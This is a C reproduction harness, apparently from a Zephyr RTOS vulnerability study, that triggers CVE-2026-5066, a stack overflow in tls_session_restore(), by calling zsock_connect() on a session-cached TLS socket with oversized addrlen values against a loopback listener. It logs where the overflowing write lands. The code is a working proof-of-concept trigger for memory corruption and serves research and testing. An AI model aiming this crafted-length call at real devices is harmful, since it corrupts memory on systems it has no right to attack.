/*
 * R27, class A. CVE-2026-5066: zsock_connect() on a TLS socket with the session cache enabled, towards a plain TCP
 * listener of the program on 127.0.0.1. tls_session_restore() of the port, unmodified, copies the caller's addrlen bytes
 * into struct sockaddr peer_addr on its stack, before the handshake. The handshake then fails (the listener never
 * answers), so tls_session_store() is not reached. One crafted call per boot, CRAFT: 1 addrlen = size + 1,
 * 2 addrlen = size + 8, 3 addrlen = 64.
 */
#include "harness.h"
#include <errno.h>
#include <zephyr/net/socket.h>
#ifndef CRAFT
#define CRAFT 1
#endif
#define PORT 4242

/* The source buffer holds 64 readable bytes, zero after the sockaddr_in. */
static union { struct sockaddr_in in; uint8_t raw[64]; } dst;
static int tls_fd;

static void t_connect(void)
{
	int r = zsock_connect(tls_fd, (struct sockaddr *)&dst, (socklen_t)arg);

	res = (r < 0) ? -errno : r;
	(void)zsock_close(tls_fd);
}

static void one(long len)
{
	const long size = (long)sizeof(struct sockaddr);
	int on = TLS_SESSION_CACHE_ENABLED;
	const char *o;
	char what[128];

	tls_fd = zsock_socket(AF_INET, SOCK_STREAM, IPPROTO_TLS_1_2);
	if (tls_fd < 0 || zsock_setsockopt(tls_fd, SOL_TLS, TLS_SESSION_CACHE, &on, sizeof(on)) != 0) {
		printk("SETUP|tls socket failed|errno=%d\n", errno);
		return;
	}
	o = run(t_connect, len);
	if (len <= size) {
		snprintk(what, sizeof(what), "struct sockaddr peer_addr[%ld]; connect addrlen=%ld; inside", size, len);
	} else {
		snprintk(what, sizeof(what), "struct sockaddr peer_addr[%ld]; connect addrlen=%ld; write from offset %ld",
			 size, len, size);
	}
	ROW("CVE-2026-5066", "tls_session_restore", what, o);
}

int main(void)
{
	const long size = (long)sizeof(struct sockaddr);
	const long crafted = (CRAFT == 1) ? size + 1 : (CRAFT == 2) ? size + 8 : 64;
	static const uint8_t loopback[4] = { 127, 0, 0, 1 };
	int srv;

	dst.in.sin_family = AF_INET;
	dst.in.sin_port = htons(PORT);
	memcpy(&dst.in.sin_addr, loopback, sizeof(loopback));

	srv = zsock_socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
	if (srv < 0 || zsock_bind(srv, (struct sockaddr *)&dst.in, sizeof(dst.in)) != 0 || zsock_listen(srv, 4) != 0) {
		printk("SETUP|listener failed|errno=%d\n", errno);
		return 0;
	}
	printk("OBJ|peer_addr|size=%ld|sockaddr_in=%u|craft=%d\n", size, (unsigned int)sizeof(struct sockaddr_in), CRAFT);

	one((long)sizeof(struct sockaddr_in));
	one(crafted);
	printk("DONE|adv_orig_tls_R27\n");
	return 0;
}
